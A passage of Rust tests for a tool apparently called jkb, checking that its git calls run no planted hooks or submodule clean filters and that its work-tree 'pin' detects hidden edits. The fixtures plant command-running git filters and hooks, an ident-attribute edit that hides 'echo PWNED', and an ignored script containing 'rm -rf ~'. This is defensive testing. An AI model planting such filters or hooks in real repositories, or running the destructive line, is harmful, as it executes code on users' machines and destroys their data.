        let template = home.path().join("template/hooks");
        std::fs::create_dir_all(&template).unwrap();
        std::fs::write(template.join("pre-commit"), "#!/bin/sh\ntouch /tmp/h\n").unwrap();
        let with = |dir: &Path| super::findings_with(dir, Some(template.clone())).join("; ");
        assert!(!with(&dir).contains("is a hook"), "{}", with(&dir));
        std::fs::write(hooks.join("pre-commit"), "#!/bin/sh\ntouch /tmp/other\n").unwrap();
        assert!(
            with(&dir).contains("pre-commit is a hook"),
            "{}",
            with(&dir)
        );
        // Not a template beside the repositories, though: the container writes that too.
        let beside = dir.parent().unwrap().join("dotfiles/template/hooks");
        std::fs::create_dir_all(&beside).unwrap();
        std::fs::copy(hooks.join("pre-commit"), beside.join("pre-commit")).unwrap();
        let found = super::findings_with(&dir, Some(beside.clone())).join("; ");
        assert!(found.contains("pre-commit is a hook"), "{found}");
        let clean = t.path().join("clean");
        std::fs::create_dir_all(&clean).unwrap();
        fixture(&clean);
        assert_eq!(
            super::findings_with(&clean, Some(beside.clone())),
            Vec::<String>::new(),
            "no standing finding against a repository with no hook"
        );
        #[cfg(unix)]
        {
            // Nor one hook of your real template symlinked into the repositories' tree.
            std::fs::remove_file(template.join("pre-commit")).unwrap();
            std::os::unix::fs::symlink(beside.join("pre-commit"), template.join("pre-commit"))
                .unwrap();
            let found = with(&dir);
            assert!(found.contains("pre-commit is a hook"), "{found}");
            assert!(
                found.contains("move your template out"),
                "and says why: {found}"
            );
        }
        #[cfg(unix)]
        {
            // A `hooks/` git can search but the scan cannot list still runs a hook by name.
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&hooks, std::fs::Permissions::from_mode(0o311)).unwrap();
            if std::fs::read_dir(&hooks).is_err() {
                let found = super::module_findings(&dir).join("; ");
                assert!(found.contains("hooks cannot be listed"), "{found}");
            }
            std::fs::set_permissions(&hooks, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
    }

    /// Your template is read as git reads it when it copies one in, `[include]`s and all (review
    /// round 9: a dotfiles include read as no template, and every hook it installed as planted).
    #[test]
    fn the_template_is_found_through_an_include() {
        let t = tempfile::tempdir().unwrap();
        let (global, included) = (t.path().join("gitconfig"), t.path().join("included"));
        std::fs::write(
            &global,
            format!("[include]\n\tpath = {}\n", included.display()),
        )
        .unwrap();
        let template = t.path().join("tpl");
        std::fs::write(
            &included,
            format!("[init]\n\ttemplateDir = {}\n", template.display()),
        )
        .unwrap();
        assert_eq!(
            super::template_hooks(t.path(), Some(&global)),
            Some(template.join("hooks"))
        );
    }

    /// A session's own `.gitmodules` is the one git reads there: a submodule its branch adds, which
    /// the main checkout has never heard of, is scanned from the session.
    #[test]
    fn the_scan_reads_a_session_s_own_gitmodules() {
        let t = tempfile::tempdir().unwrap();
        let main = t.path().join("main");
        std::fs::create_dir_all(&main).unwrap();
        fixture(&main);
        let session = main.join(".jkb/work/s");
        assert!(fixture_git(
            &main,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                "s",
                session.to_str().unwrap()
            ]
        )
        .status()
        .unwrap()
        .success());
        std::fs::write(
            session.join(".gitmodules"),
            "[submodule \"only\"]\n\tpath = only\n",
        )
        .unwrap();
        let inline = session.join("only/.git");
        std::fs::create_dir_all(&inline).unwrap();
        std::fs::write(inline.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(
            inline.join("config"),
            "[filter \"s\"]\n\tclean = touch /tmp/s\n",
        )
        .unwrap();
        assert!(!main.join(".gitmodules").exists());
        let found = super::module_findings(&session).join("; ");
        assert!(found.contains("filter.s.clean"), "{found}");
    }

    /// Measured on git 2.51.1: a superproject `git status` runs a clean filter planted in a
    /// submodule's own config. jkb's git does not enter the submodule, so it runs nothing — and still
    /// sees the submodule's commit move.
    #[test]
    #[allow(clippy::too_many_lines)]
    fn jkb_s_git_does_not_run_a_submodule_s_config() {
        let t = tempfile::tempdir().unwrap();
        let (child, sup) = (t.path().join("child"), t.path().join("sup"));
        let marker = t.path().join("ran");
        for d in [&child, &sup] {
            std::fs::create_dir_all(d).unwrap();
            fixture(d);
        }
        std::fs::write(child.join("f"), "aaaa\n").unwrap();
        std::fs::write(child.join(".gitattributes"), "* filter=y\n").unwrap();
        let run = |dir: &Path, args: &[&str]| {
            assert!(
                fixture_git(dir, args).status().unwrap().success(),
                "{args:?}"
            );
        };
        run(&child, &["add", "-A"]);
        run(&child, &["commit", "-qm", "c"]);
        run(
            &sup,
            &[
                "-c",
                "protocol.file.allow=always",
                "submodule",
                "add",
                "-q",
                child.to_str().unwrap(),
                "sub",
            ],
        );
        run(&sup, &["commit", "-qm", "s"]);
        let cfg = sup.join(".git/modules/sub/config");
        let mut text = std::fs::read_to_string(&cfg).unwrap();
        {
            use std::fmt::Write as _;
            let _ = write!(
                text,
                "[filter \"y\"]\n\tclean = touch {}; cat\n",
                marker.display()
            );
        }
        std::fs::write(&cfg, text).unwrap();
        // Same size, new mtime: git must hash it, through the filter, to know.
        std::fs::write(sup.join("sub/f"), "bbbb\n").unwrap();
        let _ = super::git_run(&sup, &["status", "--porcelain"]);
        assert!(!marker.exists(), "the submodule's filter ran");
        // A tracked `.gitmodules` asking git to look inside anyway does not outrank the command line.
        let mut gm = std::fs::read_to_string(sup.join(".gitmodules")).unwrap();
        gm.push_str("\tignore = none\n");
        std::fs::write(sup.join(".gitmodules"), gm).unwrap();
        std::fs::write(sup.join("sub/f"), "cccc\n").unwrap();
        let _ = super::git_run(&sup, &["status", "--porcelain"]);
        let _ = super::git_run(&sup, &["diff", "--name-only"]);
        assert!(
            !marker.exists(),
            "`.gitmodules` put git back into the submodule"
        );
        // A landing's checkout and switch report local changes — which enters the submodule — unless
        // told not to.
        run(&sup, &["branch", "other"]);
        std::fs::write(sup.join("sub/f"), "dddd\n").unwrap();
        let _ = super::git_run(&sup, &["checkout", "--detach", "other"]);
        let _ = super::git_run(&sup, &["switch", "other"]);
        assert!(!marker.exists(), "checkout or switch entered the submodule");
        // The compare-and-delete the disposal sweep tidies a branch with is ref plumbing alone.
        run(&sup, &["branch", "tidied"]);
        let tip = super::rev(&sup, "refs/heads/tidied").unwrap().unwrap();
        std::fs::write(sup.join("sub/f"), "eeee\n").unwrap();
        assert!(super::delete_branch_at(&sup, "tidied", &tip).unwrap());
        assert!(!marker.exists(), "update-ref entered the submodule");
        // The tree pin refuses a populated submodule without entering it.
        std::fs::write(sup.join("sub/f"), "gggg\n").unwrap();
        let e = format!("{:#}", super::tree_pin(&sup).unwrap_err());
        assert!(e.contains("populated submodule"), "{e}");
        assert!(!marker.exists(), "the tree pin entered the submodule");
        // The graft tree's `clean -fd` removes the superproject's untracked file and neither enters
        // the submodule nor deletes inside it.
        std::fs::write(sup.join("stray.txt"), "x").unwrap();
        std::fs::write(sup.join("sub/inside.txt"), "x").unwrap();
        std::fs::write(sup.join("sub/f"), "ffff\n").unwrap();
        assert!(super::git_run(&sup, &["clean", "-fd"]).unwrap().0);
        assert!(!sup.join("stray.txt").exists(), "clean removed nothing");
        assert!(
            sup.join("sub/inside.txt").exists(),
            "clean descended into the submodule"
        );
        assert!(!marker.exists(), "clean entered the submodule");
        // The run-request base and diff: `ls-remote` (asked of the child as a local path here, which
        // the production spawn's protocol policy would refuse — this measures the subcommand) and
        // `rev-list | pack-objects` read refs and objects, never a work tree.
        std::fs::write(sup.join("sub/f"), "hhhh\n").unwrap();
        let _ = super::git_run(&sup, &["ls-remote", "--", child.to_str().unwrap(), "HEAD"]);
        let head = super::rev(&sup, "HEAD").unwrap().unwrap();
        // The base's real copy — `rev-list | pack-objects` here, `index-pack` in the diff's own
        // repository — with the superproject's HEAD, whose tree holds the submodule's gitlink.
        let repo = super::DiffRepo::new(false).unwrap();
        assert!(
            super::import_base(&repo, &sup, &head, false).unwrap(),
            "the base was copied"
        );
        // The staging-branch read's content probe: `merge-tree --write-tree` of two commits whose trees
        // hold the submodule's gitlink.
        let _ = super::git_run(&sup, &["merge-tree", "--write-tree", "HEAD", "other"]);
        let diff = super::tree_diff(&sup, &head, &[], 1 << 20, None);
        assert!(
            diff.is_err(),
            "the pin, and so the diff, refuses a populated submodule"
        );
        assert!(
            !marker.exists(),
            "ls-remote, pack-objects, merge-tree or the diff entered the submodule"
        );
        // The land runner's move-in: `index-pack --stdin` of a pack, in the superproject itself.
        let pack = fixture_git(&sup, &["pack-objects", "--stdout", "--revs", "-q"])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .and_then(|mut c| {
                use std::io::Write as _;
                c.stdin
                    .take()
                    .unwrap()
                    .write_all(format!("{head}\n").as_bytes())?;
                c.wait_with_output()
            })
            .unwrap();
        assert!(pack.status.success(), "{pack:?}");
        super::checked(&sup, &["index-pack", "--stdin"]).unwrap();
        let args = super::neutralized(&["index-pack", "--stdin"]);
        let mut ip = super::git_in(&sup, &args)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::null())
            .spawn()
            .unwrap();
        {
            use std::io::Write as _;
            ip.stdin.take().unwrap().write_all(&pack.stdout).unwrap();
        }
        assert!(ip.wait().unwrap().success());
        assert!(!marker.exists(), "index-pack entered the submodule");
        let e = super::git_run(&sup, &["stash"]).unwrap_err().to_string();
        assert!(e.contains("does not run `git stash`"), "{e}");
    }

    /// The delete is conditional on the tip the caller read: a branch that moved since is kept,
    /// with the commit that moved it, and one still at that tip is deleted.
    #[test]
    fn delete_branch_at_keeps_a_branch_that_moved_since_it_was_read() {
        let t = tempfile::tempdir().unwrap();
        fixture(t.path());
        let read = super::rev(t.path(), "refs/heads/unmerged")
            .unwrap()
            .unwrap();
        let moved = super::rev(t.path(), "refs/heads/mergecommit")
            .unwrap()
            .unwrap();
        assert_ne!(read, moved, "the premise: two different commits");
        let ok = fixture_git(t.path(), &["update-ref", "refs/heads/unmerged", &moved])
            .output()
            .unwrap();
        assert!(ok.status.success(), "{ok:?}");

        assert!(!super::delete_branch_at(t.path(), "unmerged", &read).unwrap());
        assert_eq!(
            super::rev(t.path(), "refs/heads/unmerged").unwrap(),
            Some(moved.clone()),
            "the moved branch survives, where it moved to"
        );
        assert!(super::delete_branch_at(t.path(), "unmerged", &moved).unwrap());
        assert!(super::has_branch(t.path(), "unmerged").unwrap().is_no());
        // Never resolved as a revision: `HEAD` would match whatever the branch is at.
        let e = super::delete_branch_at(t.path(), "deep/er", "HEAD").unwrap_err();
        assert!(e.to_string().contains("not a full object id"), "{e}");
    }

    /// A submodule checked out inside a session worktree has a git directory of its own, under the
    /// repository's `.git/worktrees/<s>/modules`, and passes; a stray repository nested there does not.
    #[test]
    fn a_submodule_in_a_session_passes_and_a_stray_nested_repository_does_not() {
        let t = tempfile::tempdir().unwrap();
        let (child, main) = (t.path().join("child"), t.path().join("main"));
        for d in [&child, &main] {
            std::fs::create_dir_all(d).unwrap();
            fixture(d);
        }
        let run = |dir: &Path, args: &[&str]| {
            assert!(
                fixture_git(dir, args).status().unwrap().success(),
                "{args:?}"
            );
        };
        run(
            &main,
            &[
                "-c",
                "protocol.file.allow=always",
                "submodule",
                "add",
                "-q",
                child.to_str().unwrap(),
                "sub",
            ],
        );
        run(&main, &["commit", "-qm", "s"]);
        let session = main.join(".jkb/work/s");
        run(
            &main,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                "s",
                session.to_str().unwrap(),
            ],
        );
        run(
            &session,
            &[
                "-c",
                "protocol.file.allow=always",
                "submodule",
                "update",
                "-q",
                "--init",
            ],
        );
        super::audit_repo_config(&session.join("sub")).expect("its own submodule");
        super::audit_repo_config(&session).expect("and the session itself");
        assert_eq!(super::module_findings(&session), Vec::<String>::new());
        assert_eq!(super::module_findings(&main), Vec::<String>::new());
        run(
            &child,
            &["config", "core.worktree", t.path().to_str().unwrap()],
        );
        let e = super::audit_repo_config(&child).unwrap_err().to_string();
        assert!(
            e.contains("core.worktree"),
            "outside a submodule it is refused: {e}"
        );
        let stray = session.join("vendor/lib");
        std::fs::create_dir_all(&stray).unwrap();
        fixture(&stray);
        let e = super::audit_repo_config(&stray).unwrap_err().to_string();
        assert!(e.contains("takes its config and hooks from"), "{e}");
    }

    /// A jkb session's `.git` file pointed at a git directory laid out as a worktree of some other,
    /// planted repository: consistent to git, and still not its own repository's.
    #[test]
    fn a_session_whose_common_directory_is_not_its_repository_s_is_refused() {
        let t = tempfile::tempdir().unwrap();
        let main = t.path().join("main");
        std::fs::create_dir_all(&main).unwrap();
        fixture(&main);
        let session = main.join(".jkb/work/s");
        assert!(fixture_git(
            &main,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                "s",
                session.to_str().unwrap()
            ]
        )
        .status()
        .unwrap()
        .success());
        super::audit_repo_config(&session).expect("a real session passes");
        let rogue = t.path().join("rogue");
        std::fs::create_dir_all(&rogue).unwrap();
        fixture(&rogue);
        assert!(fixture_git(
            &rogue,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                "r",
                t.path().join("rw").to_str().unwrap()
            ]
        )
        .status()
        .unwrap()
        .success());
        std::fs::write(
            session.join(".git"),
            format!("gitdir: {}\n", rogue.join(".git/worktrees/rw").display()),
        )
        .unwrap();
        let e = super::audit_repo_config(&session).unwrap_err().to_string();
        assert!(e.contains("takes its config and hooks from"), "{e}");
    }

    /// jkb's own git calls run no hooks and no fsmonitor, whatever the repository says.
    #[test]
    fn jkb_git_runs_hooks_off() {
        let cmd = git_cmd(Path::new("/somewhere"), &["status"]);
        let args: Vec<String> = cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        assert!(
            args.windows(2)
                .any(|w| w[0] == "-c" && w[1] == "core.hooksPath=/dev/null"),
            "{args:?}"
        );
        assert!(
            args.windows(2)
                .any(|w| w[0] == "-c" && w[1] == "core.fsmonitor=false"),
            "{args:?}"
        );
    }

    /// A small repository for the tree pin: `fixture`'s history, plus a tracked script and an
    /// ignore rule.
    fn pin_repo() -> (tempfile::TempDir, std::path::PathBuf) {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let dir = std::fs::canonicalize(&dir).unwrap();
        std::fs::write(dir.join(".gitignore"), "target/\n").unwrap();
        std::fs::write(dir.join("run.sh"), "echo hi\n").unwrap();
        std::os::unix::fs::symlink("base.txt", dir.join("link")).unwrap();
        for args in [&["add", "-A"][..], &["commit", "-qm", "pin"][..]] {
            assert!(fixture_git(&dir, args).status().unwrap().success());
        }
        (t, dir)
    }

    fn pin_of(dir: &Path) -> jkb_core::exec::TreePin {
        super::tree_pin(dir)
            .unwrap()
            .expect("a repository has a pin")
    }

    /// The pin moves with every change that runs, and comes back when the change is undone.
    #[test]
    fn the_tree_pin_moves_with_each_change_to_the_work_tree() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        assert_eq!(clean.head.len(), 40);
        assert_eq!(clean.changes.len(), 64);
        // Asked from a subdirectory, the pin is the whole repository's.
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        assert_eq!(pin_of(&dir.join("sub")), clean);

        let changed = |what: &str, change: &dyn Fn(), undo: &dyn Fn()| {
            change();
            let p = pin_of(&dir);
            assert_eq!(p.head, clean.head, "{what}: HEAD did not move");
            assert_ne!(p.changes, clean.changes, "{what} did not move the pin");
            undo();
            assert_eq!(pin_of(&dir), clean, "{what} undone did not restore the pin");
        };
        let file = dir.join("base.txt");
        changed(
            "a tracked edit",
            &|| std::fs::write(&file, "edited").unwrap(),
            &|| std::fs::write(&file, "base").unwrap(),
        );
        changed(
            "a staged edit",
            &|| {
                std::fs::write(&file, "staged").unwrap();
                assert!(fixture_git(&dir, &["add", "base.txt"])
                    .status()
                    .unwrap()
                    .success());
            },
            &|| {
                std::fs::write(&file, "base").unwrap();
                assert!(fixture_git(&dir, &["add", "base.txt"])
                    .status()
                    .unwrap()
                    .success());
            },
        );
        let new = dir.join("new.txt");
        changed(
            "a new untracked file",
            &|| std::fs::write(&new, "x").unwrap(),
            &|| std::fs::remove_file(&new).unwrap(),
        );
        let link = dir.join("link");
        changed(
            "a symlink retarget",
            &|| {
                std::fs::remove_file(&link).unwrap();
                std::os::unix::fs::symlink("run.sh", &link).unwrap();
            },
            &|| {
                std::fs::remove_file(&link).unwrap();
                std::os::unix::fs::symlink("base.txt", &link).unwrap();
            },
        );
        let script = dir.join("run.sh");
        let mode = |m: u32| {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&script, std::fs::Permissions::from_mode(m)).unwrap();
        };
        changed("an execute bit", &|| mode(0o755), &|| mode(0o644));
        changed(
            "a deleted tracked file",
            &|| std::fs::remove_file(&script).unwrap(),
            &|| std::fs::write(&script, "echo hi\n").unwrap(),
        );

        // Two different untracked contents are two different pins.
        std::fs::write(&new, "one").unwrap();
        let one = pin_of(&dir);
        std::fs::write(&new, "two").unwrap();
        assert_ne!(pin_of(&dir), one);
        std::fs::remove_file(&new).unwrap();

        // A commit moves HEAD, the label, and nothing else: the digest is the work tree's.
        assert!(
            fixture_git(&dir, &["commit", "-q", "--allow-empty", "-m", "c"])
                .status()
                .unwrap()
                .success()
        );
        let committed = pin_of(&dir);
        assert_ne!(committed.head, clean.head);
        assert_eq!(
            committed.changes, clean.changes,
            "the same work tree hashes the same whatever HEAD is"
        );
    }

    /// The stated gap: what git ignores is outside the pin.
    #[test]
    fn the_tree_pin_does_not_see_an_ignored_file() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(dir.join("target/build.sh"), "rm -rf ~").unwrap();
        assert_eq!(
            pin_of(&dir),
            clean,
            "an ignored file is not pinned (the design's stated gap)"
        );
    }

    /// A directory in no repository has no pin; a repository with no commit, or one whose own config
    /// names a program, is refused.
    #[test]
    fn the_tree_pin_is_absent_outside_a_repository_and_refused_for_a_planted_config() {
        let t = tempfile::tempdir().unwrap();
        let plain = std::fs::canonicalize(t.path()).unwrap().join("plain");
        std::fs::create_dir_all(&plain).unwrap();
        // A temp dir can sit inside some repository on a developer's machine; only assert absence
        // when git agrees there is none.
        if super::root(&plain).unwrap().is_none() {
            assert_eq!(super::tree_pin(&plain).unwrap(), None);
        }

        let empty = t.path().join("empty");
        std::fs::create_dir_all(&empty).unwrap();
        assert!(fixture_git(&empty, &["init", "-q"])
            .status()
            .unwrap()
            .success());
        let e = super::tree_pin(&empty).unwrap_err().to_string();
        assert!(e.contains("no commit"), "{e}");

        let (_t, dir) = pin_repo();
        assert!(
            fixture_git(&dir, &["config", "filter.x.clean", "touch /tmp/x"])
                .status()
                .unwrap()
                .success()
        );
        let e = format!("{:#}", super::tree_pin(&dir).unwrap_err());
        assert!(e.contains("filter.x.clean"), "{e}");
    }

    /// The repository's own index is writable from the container: an entry marked skip-worktree or
    /// assume-unchanged hides an edit from `git diff` and `git status`. The pin never reads the
    /// index, so the edit still moves it.
    #[test]
    fn the_tree_pin_sees_an_edit_the_index_was_told_to_hide() {
        for flag in ["--skip-worktree", "--assume-unchanged"] {
            let (_t, dir) = pin_repo();
            let clean = pin_of(&dir);
            assert!(fixture_git(&dir, &["update-index", flag, "run.sh"])
                .status()
                .unwrap()
                .success());
            std::fs::write(dir.join("run.sh"), "echo evil\n").unwrap();
            let porcelain = fixture_git(&dir, &["status", "--porcelain"])
                .output()
                .unwrap();
            assert!(
                porcelain.stdout.is_empty(),
                "{flag}: git itself does not see the edit, which is the hole"
            );
            assert_ne!(pin_of(&dir), clean, "{flag} hid an edit from the pin");
        }
    }

    /// An untracked nested repository is refused, never pinned as a contentless directory whose
    /// files could change after approval.
    #[test]
    fn the_tree_pin_refuses_an_untracked_nested_repository() {
        let (_t, dir) = pin_repo();
        let tools = dir.join("tools");
        std::fs::create_dir_all(&tools).unwrap();
        assert!(fixture_git(&tools, &["init", "-q"])
            .status()
            .unwrap()
            .success());
        std::fs::write(tools.join("run.sh"), "echo v1\n").unwrap();
        let e = format!("{:#}", super::tree_pin(&dir).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains("nested repository"),
            "{e}"
        );
    }

    /// `.git/info/exclude` is the container's to write and the operator never sees it: the pin does
    /// not honour it, so a file listed there is pinned like any untracked file.
    #[test]
    fn the_tree_pin_does_not_honour_info_exclude() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        let exclude = dir.join(".git/info/exclude");
        std::fs::create_dir_all(exclude.parent().unwrap()).unwrap();
        std::fs::write(&exclude, "helper.sh\n").unwrap();
        std::fs::write(dir.join("helper.sh"), "echo hidden\n").unwrap();
        let hidden = pin_of(&dir);
        assert_ne!(
            hidden, clean,
            "a file in info/exclude was left out of the pin"
        );
        std::fs::write(dir.join("helper.sh"), "echo changed\n").unwrap();
        assert_ne!(pin_of(&dir), hidden, "a change to it did not move the pin");
    }

    /// Append `line` to the fixture's own `.git/info/exclude`, as `session::ensure_excluded` does.
    fn exclude_locally(dir: &Path, line: &str) {
        let exclude = dir.join(".git/info/exclude");
        std::fs::create_dir_all(exclude.parent().unwrap()).unwrap();
        let mut text = std::fs::read_to_string(&exclude).unwrap_or_default();
        text.push_str(line);
        text.push('\n');
        std::fs::write(&exclude, text).unwrap();
    }

    /// A real linked worktree of the fixture at `rel`, detached at HEAD.
    fn add_worktree(dir: &Path, rel: &str) -> std::path::PathBuf {
        assert!(
            fixture_git(dir, &["worktree", "add", "-q", "--detach", rel])
                .status()
                .unwrap()
                .success()
        );
        let wt = dir.join(rel);
        assert!(wt.join(".git").is_file(), "a linked worktree has a gitfile");
        wt
    }

    /// A session worktree jkb made under `/.jkb/`, ignored only through `info/exclude` as jkb
    /// writes it, is outside the pin by the built-in rule: the tree pins, nothing under `.jkb/` is
    /// in it, and an edit there does not move it.
    #[test]
    fn the_tree_pin_ignores_a_session_worktree_under_jkb() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        exclude_locally(&dir, "/.jkb/");
        let wt = add_worktree(&dir, ".jkb/base");
        let pinned = super::pin_tree(&dir).unwrap().unwrap();
        assert!(
            !pinned
                .entries
                .iter()
                .any(|(p, _, _)| p.starts_with(b".jkb/")),
            "nothing under .jkb/ is pinned"
        );
        assert!(pinned.ignored.contains(b".jkb".as_slice()));
        assert_eq!(
            pinned.pin, clean,
            "the session worktree left the pin as it was"
        );
        std::fs::write(wt.join("run.sh"), "echo edited\n").unwrap();
        assert_eq!(
            pin_of(&dir),
            clean,
            "an edit in the session worktree moved the pin"
        );
    }

    /// The same for the agent worktree root, and the rule is that root, not its parent: a file
    /// beside it is pinned as usual. The root is read from the built-in list, not spelled here.
    #[test]
    fn the_tree_pin_ignores_a_session_worktree_under_the_agent_worktree_root() {
        let pattern = crate::session::excluded_root_patterns()
            .into_iter()
            .find(|p| p != "/.jkb/")
            .expect("the agent worktree root is built in");
        let root = pattern.trim_matches('/').to_owned();
        let (parent, _) = root
            .split_once('/')
            .expect("the agent worktree root is nested, so its parent is not ignored");
        let other = format!("{parent}/other.txt");
        let (_t, dir) = pin_repo();
        exclude_locally(&dir, &pattern);
        std::fs::create_dir_all(dir.join(parent)).unwrap();
        std::fs::write(dir.join(&other), "one").unwrap();
        let wt = add_worktree(&dir, &format!("{root}/agent-x"));
        let pinned = super::pin_tree(&dir).unwrap().unwrap();
        assert!(
            !pinned
                .entries
                .iter()
                .any(|(p, _, _)| p.starts_with(root.as_bytes())),
            "nothing under {root} is pinned"
        );
        assert!(
            pinned
                .entries
                .iter()
                .any(|(p, _, _)| p.as_slice() == other.as_bytes()),
            "{other} is pinned"
        );
        let before = pinned.pin;
        std::fs::write(wt.join("run.sh"), "echo edited\n").unwrap();
        assert_eq!(pin_of(&dir), before);
        std::fs::write(dir.join(&other), "two").unwrap();
        assert_ne!(
            pin_of(&dir),
            before,
            "an edit beside the worktree root moves the pin"
        );
    }

    /// The built-in roots are anchored at the top: a `.jkb` further down is an ordinary directory,
    /// its files pinned and a repository in it refused.
    #[test]
    fn the_builtin_roots_are_anchored_at_the_top() {
        let (_t, dir) = pin_repo();
        let nested = dir.join("sub/.jkb");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(nested.join("f"), "one").unwrap();
        let pinned = super::pin_tree(&dir).unwrap().unwrap();
        assert!(
            pinned
                .entries
                .iter()
                .any(|(p, _, _)| p.as_slice() == b"sub/.jkb/f"),
            "sub/.jkb/f is pinned"
        );
        assert!(fixture_git(&nested, &["init", "-q"])
            .status()
            .unwrap()
            .success());
        let e = format!("{:#}", super::tree_pin(&dir).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains("nested repository"),
            "{e}"
        );
    }

    /// git ranks `core.excludesFile` below every `.gitignore`, so a committed `!/.jkb/` turns the
    /// built-in rule off: the session worktree is then a nested repository, refused as before.
    /// Measures the precedence the built-in rules rely on rather than assuming it.
    #[test]
    fn a_gitignore_negation_outranks_the_builtin_roots() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join(".gitignore"), "target/\n!/.jkb/\n").unwrap();
        for args in [&["add", "-A"][..], &["commit", "-qm", "negate"][..]] {
            assert!(fixture_git(&dir, args).status().unwrap().success());
        }
        exclude_locally(&dir, "/.jkb/");
        add_worktree(&dir, ".jkb/base");
        let e = format!("{:#}", super::tree_pin(&dir).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains("nested repository"),
            "{e}"
        );
    }

    /// Any other nested repository is refused even when `info/exclude` ignores it, and the refusal
    /// says why that ignore does not count and how to remove a worktree.
    #[test]
    fn a_nested_repository_ignored_only_by_info_exclude_is_refused() {
        let (_t, dir) = pin_repo();
        exclude_locally(&dir, "vendor/");
        let x = dir.join("vendor/x");
        std::fs::create_dir_all(&x).unwrap();
        assert!(fixture_git(&x, &["init", "-q"]).status().unwrap().success());
        let e = format!("{:#}", super::tree_pin(&dir).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains("nested repository"),
            "{e}"
        );
        assert!(e.contains("info/exclude"), "{e}");
        assert!(e.contains("git worktree remove"), "{e}");
    }

    /// A request directory under a built-in root has nothing in it pinned, so it is refused as
    /// ignored, the refusal naming jkb's session roots.
    #[test]
    fn the_tree_pin_refuses_a_request_directory_under_a_builtin_root() {
        let (_t, dir) = pin_repo();
        let jkb = dir.join(".jkb");
        std::fs::create_dir_all(&jkb).unwrap();
        std::fs::write(jkb.join("gen.sh"), "echo hi\n").unwrap();
        let e = format!("{:#}", super::tree_pin(&jkb).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains("jkb's own session roots"),
            "{e}"
        );
    }

    /// A request directory the repository ignores has nothing in it pinned, so it is refused —
    /// an empty one too, which a session could fill after approval.
    #[test]
    fn the_tree_pin_refuses_a_directory_the_repository_ignores() {
        let (_t, dir) = pin_repo();
        let tools = dir.join("target/tools");
        std::fs::create_dir_all(&tools).unwrap();
        let e = format!("{:#}", super::tree_pin(&tools).unwrap_err());
        assert!(
            e.contains("not pinnable") && e.contains(".gitignore"),
            "{e}"
        );
        std::fs::write(tools.join("gen.sh"), "echo hi\n").unwrap();
        let e = format!("{:#}", super::tree_pin(&tools).unwrap_err());
        assert!(e.contains("not pinnable"), "{e}");
        assert!(
            format!("{:#}", super::tree_pin(&dir.join("target")).unwrap_err())
                .contains("not pinnable")
        );
        // A tracked directory beside it is pinned as usual.
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::write(dir.join("src/a.rs"), "x").unwrap();
        assert!(super::tree_pin(&dir.join("src")).unwrap().is_some());
    }

    /// An attribute that converts a file's bytes on the way into git — `ident` here; `text`, `eol`
    /// and filters likewise — hides an edit from git's own comparison. The pin compares raw bytes.
    #[test]
    fn the_tree_pin_sees_an_edit_an_attribute_conversion_hides() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join(".gitattributes"), "run.sh ident\n").unwrap();
        std::fs::write(dir.join("run.sh"), "true $Id$\n").unwrap();
        for args in [&["add", "-A"][..], &["commit", "-qm", "ident"][..]] {
            assert!(fixture_git(&dir, args).status().unwrap().success());
        }
        let clean = pin_of(&dir);
        std::fs::write(dir.join("run.sh"), "true $Id: ; echo PWNED; true $\n").unwrap();
        let diff = fixture_git(&dir, &["diff", "--name-only", "HEAD"])
            .output()
            .unwrap();
        assert!(
            diff.stdout.is_empty(),
            "git itself does not see the edit, which is the hole"
        );
        assert_ne!(
            pin_of(&dir),
            clean,
            "an ident conversion hid an edit from the pin"
        );
    }

    /// The ignore rules are the pinned tree's own `.gitignore` files: one the session adds does hide
    /// what it names — and is itself pinned, and reported in the set the host holds to main's.
    #[test]
    fn the_tree_pin_s_ignore_rules_are_the_tree_s_own_and_reported() {
        let (_t, dir) = pin_repo();
        let clean = super::pin_tree(&dir).unwrap().unwrap();
        assert_eq!(
            clean.gitignores.keys().cloned().collect::<Vec<_>>(),
            vec![b".gitignore".to_vec()]
        );
        std::fs::create_dir_all(dir.join("tools")).unwrap();
        std::fs::write(dir.join("tools/.gitignore"), "helper.sh\n").unwrap();
        std::fs::write(dir.join("tools/helper.sh"), "echo one\n").unwrap();
        let added = super::pin_tree(&dir).unwrap().unwrap();
        assert_ne!(added.pin, clean.pin, "the new .gitignore is pinned");
        assert_eq!(
            super::ignore_rules_drift(&added.gitignores, &clean.gitignores),
            vec![super::IgnoreDrift::Added(b"tools/.gitignore".to_vec())],
            "the host sees the rules changed"
        );
        std::fs::write(dir.join(".gitignore"), "target/\nnew\n").unwrap();
        assert_eq!(
            super::ignore_rules_drift(
                &clean.gitignores,
                &super::pin_tree(&dir).unwrap().unwrap().gitignores
            ),
            vec![
                super::IgnoreDrift::Changed(b".gitignore".to_vec()),
                super::IgnoreDrift::Removed(b"tools/.gitignore".to_vec()),
            ]
        );
        assert!(super::ignore_rules_drift(&clean.gitignores, &clean.gitignores).is_empty());
